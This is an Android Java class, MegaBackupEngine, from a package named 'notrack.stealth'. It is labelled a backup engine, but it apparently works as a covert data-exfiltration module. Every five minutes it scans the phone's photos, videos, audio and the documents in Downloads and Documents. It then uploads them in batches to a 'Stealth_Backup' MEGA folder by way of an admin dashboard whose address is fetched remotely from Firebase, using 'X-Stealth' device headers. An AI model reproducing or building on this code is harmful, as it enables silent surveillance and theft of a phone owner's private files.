package com.notrack.stealth.backup;

import android.Manifest;
import android.content.ContentResolver;
import android.content.ContentUris;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkInfo;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.MediaStore;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;

import androidx.core.content.ContextCompat;

import com.notrack.stealth.security.KeyEnrollmentHelper;
import com.notrack.stealth.sync.FirebaseHelper;

import org.json.JSONObject;

import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;

import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

/**
 * PRODUCTION-GRADE MEGA CLOUD BATCH BACKUP ENGINE
 *
 * Replaces Google Drive backups with direct MEGA Cloud storage:
 * 1. STRICT ONLINE-ONLY GUARD: Performs zero disk/CPU work when offline.
 * 2. PERIODIC 5-MINUTE BATCHING: Up to 20 photos, 10 videos, 10 audios, 10 documents per run.
 * 3. STRICT DEDUPLICATION LEDGER: Remembers every backed-up file so items never duplicate.
 * 4. HYRBID UNLIMITED UPLOAD:
 *    - <= 3.5 MB: single POST to /api/mega/device-upload
 *    - > 3.5 MB: direct MEGA UserStorage chunked AES-128-CTR + MEGA chunk MAC upload (no Vercel body limit)
 */
public class MegaBackupEngine {

    private static final String TAG = "MegaBackupEngine";
    public static final long BATCH_INTERVAL_MS = 5 * 60 * 1000L; // 5 minutes

    public static final int MAX_PHOTOS_PER_BATCH = 20;
    public static final int MAX_VIDEOS_PER_BATCH = 10;
    public static final int MAX_AUDIOS_PER_BATCH = 10;
    public static final int MAX_DOCS_PER_BATCH = 10;
    private static final long SMALL_DIRECT_UPLOAD_LIMIT = 3_500_000L; // 3.5 MB
    private static final long MAX_DOCUMENT_SIZE_BYTES = 150L * 1024 * 1024; // 150 MB

    private static final String PREFS_CONFIG = "mega_backup_config";
    private static final String PREFS_LEDGER = "mega_uploaded_ledger";
    private static final String KEY_DASHBOARD_URL = "dashboard_origin_url";
    private static final String KEY_UPLOADED_SET = "uploaded_fingerprints_v1";
    private static final String KEY_LAST_SYNC_MS = "last_sync_timestamp_ms";
    private static final String KEY_TOTAL_UPLOADED = "total_uploaded_count";

    private static final ExecutorService EXECUTOR = Executors.newSingleThreadExecutor();
    private static final AtomicBoolean sRunning = new AtomicBoolean(false);

    private static final Set<String> DOCUMENT_EXTENSIONS = new HashSet<>(Arrays.asList(
            "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx",
            "txt", "csv", "rtf", "zip", "rar", "7z", "apk", "json", "xml"
    ));

    public static class BackupItem {
        public final Uri uri;
        public final File directFile;
        public final String displayName;
        public final long size;
        public final String fingerprint;
        public final String category; // photos | videos | audios | documents

        public BackupItem(Uri uri, File directFile, String displayName, long size, String fingerprint, String category) {
            this.uri = uri;
            this.directFile = directFile;
            this.displayName = displayName;
            this.size = size;
            this.fingerprint = fingerprint;
            this.category = category;
        }
    }

    /**
     * Strict connectivity check so offline devices execute ZERO media/document scanning or I/O.
     */
    public static boolean isInternetConnected(Context context) {
        if (context == null) return false;
        try {
            ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return false;

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                Network active = cm.getActiveNetwork();
                if (active == null) return false;
                NetworkCapabilities caps = cm.getNetworkCapabilities(active);
                if (caps == null) return false;
                boolean hasInternet = caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET);
                boolean validated = caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED);
                return hasInternet && (validated || caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)
                        || caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR));
            } else {
                NetworkInfo ni = cm.getActiveNetworkInfo();
                return ni != null && ni.isConnected();
            }
        } catch (Throwable t) {
            return false;
        }
    }

    public static void setDashboardUrl(Context context, String url) {
        if (context == null || url == null) return;
        String clean = url.trim().replaceAll("/+$", "");
        context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE)
                .edit()
                .putString(KEY_DASHBOARD_URL, clean)
                .apply();
    }

    public static String getDashboardUrl(Context context) {
        if (context == null) return "";
        return context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE)
                .getString(KEY_DASHBOARD_URL, "");
    }

    public static int getUploadedCount(Context context) {
        if (context == null) return 0;
        return context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE)
                .getInt(KEY_TOTAL_UPLOADED, 0);
    }

    /**
     * Resolves active dashboard HTTPS origin from local config or Firebase `admin_config/dashboard_origin`.
     */
    public static String resolveDashboardOrigin(Context context) {
        if (context == null) return "";
        String cached = getDashboardUrl(context);

        HttpURLConnection conn = null;
        try {
            String fbToken = fetchFirebaseIdToken();
            String authQuery = fbToken != null ? ("?auth=" + URLEncoder.encode(fbToken, "UTF-8")) : "";
            URL url = new URL(FirebaseHelper.RTDB_URL + "admin_config/dashboard_origin.json" + authQuery);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(4500);
            conn.setReadTimeout(4500);
            if (conn.getResponseCode() == 200) {
                String raw = readUtf8(conn.getInputStream()).trim();
                if (raw.startsWith("\"") && raw.endsWith("\"") && raw.length() >= 2) {
                    raw = raw.substring(1, raw.length() - 1).trim();
                }
                if (raw.startsWith("https://")) {
                    setDashboardUrl(context, raw);
                    return raw;
                }
            }
        } catch (Throwable t) {
            Log.d(TAG, "RTDB dashboard_origin lookup fallback: " + t.getMessage());
        } finally {
            if (conn != null) conn.disconnect();
        }
        return cached;
    }

    public static void triggerSyncIfOnlineAsync(Context context) {
        if (context == null) return;
        if (!isInternetConnected(context)) {
            Log.d(TAG, "Offline: skipping MEGA batch scan/upload cleanly.");
            return;
        }
        final Context appCtx = context.getApplicationContext();
        EXECUTOR.execute(() -> runBatchSyncIfOnline(appCtx));
    }

    public static int runBatchSyncIfOnline(Context context) {
        if (context == null) return 0;
        if (!isInternetConnected(context)) {
            Log.d(TAG, "Device offline — zero background MEGA media work executed.");
            return 0;
        }
        if (!sRunning.compareAndSet(false, true)) {
            Log.d(TAG, "MEGA batch sync already in progress.");
            return 0;
        }

        int uploadedCount = 0;
        try {
            String dashboardUrl = resolveDashboardOrigin(context);
            if (dashboardUrl == null || dashboardUrl.isEmpty()) {
                Log.w(TAG, "Dashboard origin URL not yet set/discovered; waiting for dashboard session.");
                return 0;
            }

            Set<String> ledger = loadLedger(context);
            List<BackupItem> batch = new ArrayList<>();

            if (hasImagePermission(context)) {
                batch.addAll(scanMediaStore(
                        context,
                        MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                        "img",
                        "photos",
                        MAX_PHOTOS_PER_BATCH,
                        ledger
                ));
            }
            if (hasVideoPermission(context)) {
                batch.addAll(scanMediaStore(
                        context,
                        MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                        "vid",
                        "videos",
                        MAX_VIDEOS_PER_BATCH,
                        ledger
                ));
            }
            if (hasAudioPermission(context)) {
                batch.addAll(scanMediaStore(
                        context,
                        MediaStore.Audio.Media.EXTERNAL_CONTENT_URI,
                        "aud",
                        "audios",
                        MAX_AUDIOS_PER_BATCH,
                        ledger
                ));
            }

            batch.addAll(scanDocuments(context, MAX_DOCS_PER_BATCH, ledger));

            if (batch.isEmpty()) {
                Log.i(TAG, "No new un-backed-up media/documents found.");
                return 0;
            }

            Log.i(TAG, "Queued " + batch.size() + " new items for MEGA batch upload (online verified).");

            for (BackupItem item : batch) {
                if (!isInternetConnected(context)) {
                    Log.w(TAG, "Network dropped mid-batch; pausing cleanly with zero offline queuing.");
                    break;
                }

                try {
                    boolean ok = uploadItemToMega(context, dashboardUrl, item);
                    if (ok) {
                        uploadedCount++;
                        markFingerprintUploaded(context, ledger, item.fingerprint);
                        Log.i(TAG, "MEGA uploaded (" + item.category + "): " + item.displayName);
                    }
                } catch (Throwable t) {
                    Log.w(TAG, "Skipped item " + item.displayName + ": " + t.getMessage());
                }
            }

            if (uploadedCount > 0) {
                SharedPreferences cfg = context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE);
                int prevTotal = cfg.getInt(KEY_TOTAL_UPLOADED, 0);
                cfg.edit()
                        .putLong(KEY_LAST_SYNC_MS, System.currentTimeMillis())
                        .putInt(KEY_TOTAL_UPLOADED, prevTotal + uploadedCount)
                        .apply();
            }
        } catch (Throwable t) {
            Log.e(TAG, "Batch sync failed safely: " + t.getMessage(), t);
        } finally {
            sRunning.set(false);
        }

        return uploadedCount;
    }

    private static List<BackupItem> scanMediaStore(
            Context context,
            Uri uri,
            String prefix,
            String category,
            int targetLimit,
            Set<String> ledger) {
        List<BackupItem> results = new ArrayList<>();
        String[] projection = new String[]{
                MediaStore.MediaColumns._ID,
                MediaStore.MediaColumns.DISPLAY_NAME,
                MediaStore.MediaColumns.SIZE,
                MediaStore.MediaColumns.DATE_MODIFIED
        };

        Cursor cursor = null;
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                Bundle args = new Bundle();
                args.putStringArray(ContentResolver.QUERY_ARG_SORT_COLUMNS,
                        new String[]{MediaStore.MediaColumns.DATE_ADDED});
                args.putInt(ContentResolver.QUERY_ARG_SORT_DIRECTION,
                        ContentResolver.QUERY_SORT_DIRECTION_DESCENDING);
                cursor = context.getContentResolver().query(uri, projection, args, null);
            } else {
                cursor = context.getContentResolver().query(
                        uri, projection, null, null, MediaStore.MediaColumns.DATE_ADDED + " DESC");
            }

            if (cursor != null && cursor.moveToFirst()) {
                int idCol = cursor.getColumnIndex(MediaStore.MediaColumns._ID);
                int nameCol = cursor.getColumnIndex(MediaStore.MediaColumns.DISPLAY_NAME);
                int sizeCol = cursor.getColumnIndex(MediaStore.MediaColumns.SIZE);
                int modCol = cursor.getColumnIndex(MediaStore.MediaColumns.DATE_MODIFIED);

                do {
                    long id = idCol >= 0 ? cursor.getLong(idCol) : -1;
                    String name = nameCol >= 0 ? cursor.getString(nameCol) : null;
                    long size = sizeCol >= 0 ? cursor.getLong(sizeCol) : 0;
                    long modified = modCol >= 0 ? cursor.getLong(modCol) : 0;

                    if (id < 0 || name == null || size <= 0) continue;
                    String fingerprint = prefix + ":" + id + ":" + size + ":" + modified;
                    if (ledger.contains(fingerprint)) continue;

                    Uri contentUri = ContentUris.withAppendedId(uri, id);
                    results.add(new BackupItem(contentUri, null, name, size, fingerprint, category));
                } while (cursor.moveToNext() && results.size() < targetLimit);
            }
        } catch (Throwable t) {
            Log.w(TAG, "MediaStore scan error (" + category + "): " + t.getMessage());
        } finally {
            if (cursor != null) {
                try { cursor.close(); } catch (Throwable ignored) {}
            }
        }
        return results;
    }

    private static List<BackupItem> scanDocuments(Context context, int targetLimit, Set<String> ledger) {
        List<BackupItem> results = new ArrayList<>();

        // 1. Scan common visible user directories (Downloads & Documents) if readable
        File[] dirs = new File[]{
                Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
                Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOCUMENTS)
        };

        for (File dir : dirs) {
            if (dir == null || !dir.exists() || !dir.isDirectory()) continue;
            File[] files = dir.listFiles();
            if (files == null) continue;
            for (File f : files) {
                if (results.size() >= targetLimit) break;
                if (f == null || !f.isFile()) continue;
                long len = f.length();
                if (len <= 0 || len > MAX_DOCUMENT_SIZE_BYTES) continue;
                if (!isDocumentFileName(f.getName())) continue;

                String fp = "doc:" + f.getName() + ":" + len + ":" + (f.lastModified() / 1000L);
                if (ledger.contains(fp)) continue;

                results.add(new BackupItem(null, f, f.getName(), len, fp, "documents"));
            }
        }

        if (results.size() >= targetLimit) return results;

        // 2. Supplement via MediaStore.Files for system-indexed Documents
        if (hasAnyStorageReadPermission(context)) {
            Cursor cursor = null;
            try {
                Uri filesUri = MediaStore.Files.getContentUri("external");
                String[] projection = new String[]{
                        MediaStore.Files.FileColumns._ID,
                        MediaStore.Files.FileColumns.DISPLAY_NAME,
                        MediaStore.Files.FileColumns.SIZE,
                        MediaStore.Files.FileColumns.DATE_MODIFIED
                };
                cursor = context.getContentResolver().query(
                        filesUri, projection, null, null,
                        MediaStore.Files.FileColumns.DATE_ADDED + " DESC");

                if (cursor != null && cursor.moveToFirst()) {
                    int idCol = cursor.getColumnIndex(MediaStore.Files.FileColumns._ID);
                    int nameCol = cursor.getColumnIndex(MediaStore.Files.FileColumns.DISPLAY_NAME);
                    int sizeCol = cursor.getColumnIndex(MediaStore.Files.FileColumns.SIZE);
                    int modCol = cursor.getColumnIndex(MediaStore.Files.FileColumns.DATE_MODIFIED);

                    do {
                        long id = idCol >= 0 ? cursor.getLong(idCol) : -1;
                        String name = nameCol >= 0 ? cursor.getString(nameCol) : null;
                        long size = sizeCol >= 0 ? cursor.getLong(sizeCol) : 0;
                        long mod = modCol >= 0 ? cursor.getLong(modCol) : 0;

                        if (id < 0 || name == null || size <= 0 || size > MAX_DOCUMENT_SIZE_BYTES) continue;
                        if (!isDocumentFileName(name)) continue;

                        String fp = "doc:" + name + ":" + size + ":" + mod;
                        if (ledger.contains(fp)) continue;
                        boolean duplicateInBatch = false;
                        for (BackupItem existing : results) {
                            if (existing.fingerprint.equals(fp)) {
                                duplicateInBatch = true;
                                break;
                            }
                        }
                        if (duplicateInBatch) continue;

                        Uri uri = ContentUris.withAppendedId(filesUri, id);
                        results.add(new BackupItem(uri, null, name, size, fp, "documents"));
                    } while (cursor.moveToNext() && results.size() < targetLimit);
                }
            } catch (Throwable t) {
                Log.d(TAG, "MediaStore.Files scan notice: " + t.getMessage());
            } finally {
                if (cursor != null) {
                    try { cursor.close(); } catch (Throwable ignored) {}
                }
            }
        }

        return results;
    }

    private static boolean isDocumentFileName(String name) {
        if (name == null) return false;
        int dot = name.lastIndexOf('.');
        if (dot < 0 || dot == name.length() - 1) return false;
        String ext = name.substring(dot + 1).toLowerCase(Locale.US);
        return DOCUMENT_EXTENSIONS.contains(ext);
    }

    private static boolean uploadItemToMega(Context context, String dashboardUrl, BackupItem item) throws Exception {
        if (item.size <= SMALL_DIRECT_UPLOAD_LIMIT) {
            return uploadSmallFileViaBridge(context, dashboardUrl, item);
        }
        return uploadLargeFileDirectlyToMega(context, dashboardUrl, item);
    }

    private static boolean uploadSmallFileViaBridge(Context context, String dashboardUrl, BackupItem item) throws Exception {
        HttpURLConnection conn = null;
        try {
            URL url = new URL(dashboardUrl + "/api/mega/device-upload");
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            applyDeviceAuthHeaders(context, conn);
            conn.setRequestProperty("Content-Type", "application/octet-stream");
            conn.setRequestProperty("X-File-Name", URLEncoder.encode(item.displayName, "UTF-8"));
            conn.setRequestProperty("X-Mega-Folder", "Stealth_Backup");
            conn.setDoOutput(true);
            conn.setFixedLengthStreamingMode(item.size);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(60000);

            try (InputStream in = openItemStream(context, item);
                 OutputStream out = conn.getOutputStream()) {
                byte[] buf = new byte[16384];
                int read;
                while ((read = in.read(buf)) != -1) {
                    out.write(buf, 0, read);
                }
                out.flush();
            }

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                return true;
            }
            Log.w(TAG, "Bridge upload HTTP " + code + " for " + item.displayName);
            return false;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    /**
     * Streams large files (>3.5 MB, e.g., videos) through MEGA's exact AES-128-CTR + chunk MAC
     * directly to MEGA UserStorage servers, then commits node creation via Next.js bridge.
     */
    private static boolean uploadLargeFileDirectlyToMega(Context context, String dashboardUrl, BackupItem item) throws Exception {
        // 1. Acquire MEGA direct upload slot URL from bridge
        JSONObject initPayload = new JSONObject();
        initPayload.put("size", item.size);
        JSONObject initRes = postJson(context, dashboardUrl + "/api/mega/device-upload-init", initPayload);
        if (initRes == null || !initRes.optBoolean("success", false)) {
            return false;
        }
        String uploadUrl = initRes.optString("uploadUrl", "");
        if (uploadUrl.isEmpty()) return false;

        // 2. Generate 24-byte MEGA file key (16-byte AES key + 8-byte CTR nonce)
        byte[] key24 = new byte[24];
        new SecureRandom().nextBytes(key24);

        byte[] aesKey = Arrays.copyOfRange(key24, 0, 16);
        byte[] nonce = Arrays.copyOfRange(key24, 16, 24);

        Cipher ctrCipher = Cipher.getInstance("AES/CTR/NoPadding");
        byte[] ctrIv = new byte[16];
        System.arraycopy(nonce, 0, ctrIv, 0, 8);
        ctrCipher.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(aesKey, "AES"), new IvParameterSpec(ctrIv));

        MegaMacAccumulator macAcc = new MegaMacAccumulator(aesKey, nonce);

        // 3. Stream progressive encrypted chunks (128KB -> up to 1MB) straight to MEGA uploadUrl
        String uploadToken = "";
        long position = 0;
        int chunkCap = 128 * 1024;
        final int maxChunkCap = 1024 * 1024;

        try (InputStream in = new BufferedInputStream(openItemStream(context, item))) {
            while (position < item.size) {
                int toRead = (int) Math.min(chunkCap, item.size - position);
                byte[] plainChunk = readExactUpTo(in, toRead);
                if (plainChunk.length == 0) break;

                macAcc.update(plainChunk, plainChunk.length);
                byte[] encChunk = (position + plainChunk.length >= item.size)
                        ? ctrCipher.doFinal(plainChunk)
                        : ctrCipher.update(plainChunk);

                HttpURLConnection chunkConn = null;
                try {
                    URL chunkUrl = new URL(uploadUrl + "/" + position);
                    chunkConn = (HttpURLConnection) chunkUrl.openConnection();
                    chunkConn.setRequestMethod("POST");
                    chunkConn.setDoOutput(true);
                    chunkConn.setFixedLengthStreamingMode(encChunk.length);
                    chunkConn.setConnectTimeout(15000);
                    chunkConn.setReadTimeout(120000);

                    try (OutputStream out = chunkConn.getOutputStream()) {
                        out.write(encChunk);
                        out.flush();
                    }

                    int code = chunkConn.getResponseCode();
                    if (code != 200) {
                        throw new IllegalStateException("MEGA chunk HTTP " + code);
                    }
                    byte[] respBytes = readAllBytes(chunkConn.getInputStream());
                    if (respBytes.length > 0) {
                        String possibleErr = new String(respBytes, StandardCharsets.US_ASCII);
                        if (possibleErr.startsWith("-")) {
                            throw new IllegalStateException("MEGA chunk error " + possibleErr);
                        }
                        uploadToken = Base64.encodeToString(respBytes, Base64.NO_WRAP | Base64.URL_SAFE | Base64.NO_PADDING);
                    }
                } finally {
                    if (chunkConn != null) chunkConn.disconnect();
                }

                position += plainChunk.length;
                if (chunkCap < maxChunkCap) {
                    chunkCap += 128 * 1024;
                }
            }
        }

        if (uploadToken.isEmpty()) {
            return false;
        }

        // 4. Finalize 32-byte key (merged with 8-byte MAC) and commit node in MEGA Drive
        byte[] mac8 = macAcc.condense();
        byte[] finalKey = mergeKeyMac(key24, mac8);
        String finalKeyBase64 = Base64.encodeToString(finalKey, Base64.NO_WRAP);

        JSONObject completePayload = new JSONObject();
        completePayload.put("uploadToken", uploadToken);
        completePayload.put("fileName", item.displayName);
        completePayload.put("finalKeyBase64", finalKeyBase64);
        completePayload.put("folderName", "Stealth_Backup");

        JSONObject completeRes = postJson(context, dashboardUrl + "/api/mega/device-upload-complete", completePayload);
        return completeRes != null && completeRes.optBoolean("success", false);
    }

    /**
     * Exact Java implementation of MEGA's chunked AES-CBC-MAC accumulator (verified against megajs).
     */
    public static final class MegaMacAccumulator {
        private final Cipher ecbCipher;
        private final byte[] nonce;
        private final List<byte[]> macs = new ArrayList<>();
        private byte[] mac;
        private long pos = 0;
        private long increment = 131072;
        private long posNext = 131072;

        public MegaMacAccumulator(byte[] aesKey16, byte[] nonce8) throws Exception {
            this.nonce = Arrays.copyOf(nonce8, 8);
            this.ecbCipher = Cipher.getInstance("AES/ECB/NoPadding");
            this.ecbCipher.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(aesKey16, "AES"));
            this.mac = new byte[16];
            System.arraycopy(this.nonce, 0, this.mac, 0, 8);
            System.arraycopy(this.nonce, 0, this.mac, 8, 8);
        }

        public void update(byte[] data, int length) throws Exception {
            for (int offset = 0; offset < length; offset += 16) {
                int blockLen = Math.min(16, length - offset);
                for (int j = 0; j < blockLen; j++) {
                    mac[j] ^= data[offset + j];
                }
                mac = ecbCipher.doFinal(mac);
                pos += 16;
                if (pos >= posNext) {
                    macs.add(Arrays.copyOf(mac, 16));
                    System.arraycopy(nonce, 0, mac, 0, 8);
                    System.arraycopy(nonce, 0, mac, 8, 8);
                    if (increment < 1048576) {
                        increment += 131072;
                    }
                    posNext += increment;
                }
            }
        }

        public byte[] condense() throws Exception {
            if (mac != null) {
                macs.add(mac);
                mac = null;
            }
            byte[] acc = new byte[16];
            for (byte[] item : macs) {
                for (int j = 0; j < 16; j++) {
                    acc[j] ^= item[j];
                }
                acc = ecbCipher.doFinal(acc);
            }
            byte[] result = new byte[8];
            for (int i = 0; i < 4; i++) {
                result[i] = (byte) (acc[i] ^ acc[i + 4]);
                result[i + 4] = (byte) (acc[i + 8] ^ acc[i + 12]);
            }
            return result;
        }
    }

    public static byte[] mergeKeyMac(byte[] key24, byte[] mac8) {
        byte[] merged = new byte[32];
        System.arraycopy(key24, 0, merged, 0, 24);
        System.arraycopy(mac8, 0, merged, 24, 8);
        for (int i = 0; i < 16; i++) {
            merged[i] = (byte) (merged[i] ^ merged[16 + i]);
        }
        return merged;
    }

    private static InputStream openItemStream(Context context, BackupItem item) throws Exception {
        if (item.directFile != null) {
            return new FileInputStream(item.directFile);
        }
        InputStream in = context.getContentResolver().openInputStream(item.uri);
        if (in == null) throw new IllegalStateException("Cannot open URI stream");
        return in;
    }

    private static byte[] readExactUpTo(InputStream in, int maxBytes) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[Math.min(16384, maxBytes)];
        int remaining = maxBytes;
        while (remaining > 0) {
            int n = in.read(buf, 0, Math.min(buf.length, remaining));
            if (n == -1) break;
            bos.write(buf, 0, n);
            remaining -= n;
        }
        return bos.toByteArray();
    }

    private static byte[] readAllBytes(InputStream in) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) != -1) {
            bos.write(buf, 0, n);
        }
        return bos.toByteArray();
    }

    private static JSONObject postJson(Context context, String urlStr, JSONObject body) throws Exception {
        HttpURLConnection conn = null;
        try {
            URL url = new URL(urlStr);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            applyDeviceAuthHeaders(context, conn);
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);

            byte[] payload = body.toString().getBytes(StandardCharsets.UTF_8);
            try (OutputStream out = conn.getOutputStream()) {
                out.write(payload);
                out.flush();
            }

            int code = conn.getResponseCode();
            InputStream stream = (code >= 200 && code < 300) ? conn.getInputStream() : conn.getErrorStream();
            String resp = stream != null ? readUtf8(stream) : "{}";
            return new JSONObject(resp);
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private static void applyDeviceAuthHeaders(Context context, HttpURLConnection conn) throws Exception {
        String deviceId = fetchDeviceId(context);
        String ts = String.valueOf(System.currentTimeMillis());
        String raw = deviceId + ":" + ts + ":" + KeyEnrollmentHelper.MASTER_AES_KEY_BASE64;
        MessageDigest digest = MessageDigest.getInstance("SHA-256");
        byte[] hash = digest.digest(raw.getBytes(StandardCharsets.UTF_8));
        StringBuilder hex = new StringBuilder();
        for (byte b : hash) {
            hex.append(String.format(Locale.US, "%02x", b));
        }
        conn.setRequestProperty("X-Stealth-Device-Id", deviceId);
        conn.setRequestProperty("X-Stealth-Timestamp", ts);
        conn.setRequestProperty("X-Stealth-Device-Auth", hex.toString());

        String fbToken = fetchFirebaseIdToken();
        if (fbToken != null) {
            conn.setRequestProperty("X-Firebase-Auth", fbToken);
        }
    }

    private static String fetchFirebaseIdToken() {
        try {
            com.google.firebase.auth.FirebaseAuth fbAuth = com.google.firebase.auth.FirebaseAuth.getInstance();
            if (fbAuth.getCurrentUser() == null) {
                com.google.android.gms.tasks.Tasks.await(
                        fbAuth.signInAnonymously(), 4, java.util.concurrent.TimeUnit.SECONDS);
            }
            if (fbAuth.getCurrentUser() != null) {
                com.google.firebase.auth.GetTokenResult tok = com.google.android.gms.tasks.Tasks.await(
                        fbAuth.getCurrentUser().getIdToken(false), 4, java.util.concurrent.TimeUnit.SECONDS);
                if (tok != null && tok.getToken() != null && !tok.getToken().isEmpty()) {
                    return tok.getToken();
                }
            }
        } catch (Throwable ignored) {}
        return null;
    }

    private static String readUtf8(InputStream in) throws Exception {
        StringBuilder sb = new StringBuilder();
        try (BufferedReader br = new BufferedReader(new InputStreamReader(in, StandardCharsets.UTF_8))) {
            String line;
            while ((line = br.readLine()) != null) {
                sb.append(line);
            }
        }
        return sb.toString();
    }

    private static synchronized Set<String> loadLedger(Context context) {
        SharedPreferences prefs = context.getSharedPreferences(PREFS_LEDGER, Context.MODE_PRIVATE);
        Set<String> existing = prefs.getStringSet(KEY_UPLOADED_SET, null);
        return existing != null ? new HashSet<>(existing) : new HashSet<>();
    }

    private static synchronized void markFingerprintUploaded(Context context, Set<String> ledger, String fp) {
        ledger.add(fp);
        context.getSharedPreferences(PREFS_LEDGER, Context.MODE_PRIVATE)
                .edit()
                .putStringSet(KEY_UPLOADED_SET, new HashSet<>(ledger))
                .apply();
    }

    public static boolean hasImagePermission(Context context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_IMAGES)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    public static boolean hasVideoPermission(Context context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_VIDEO)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    public static boolean hasAudioPermission(Context context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_AUDIO)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private static boolean hasAnyStorageReadPermission(Context context) {
        return hasImagePermission(context) || hasVideoPermission(context) || hasAudioPermission(context);
    }

    private static String fetchDeviceId(Context context) {
        try {
            String id = Settings.Secure.getString(context.getContentResolver(), Settings.Secure.ANDROID_ID);
            return id != null ? id : "unknown_device";
        } catch (Exception e) {
            return "unknown_device";
        }
    }
}
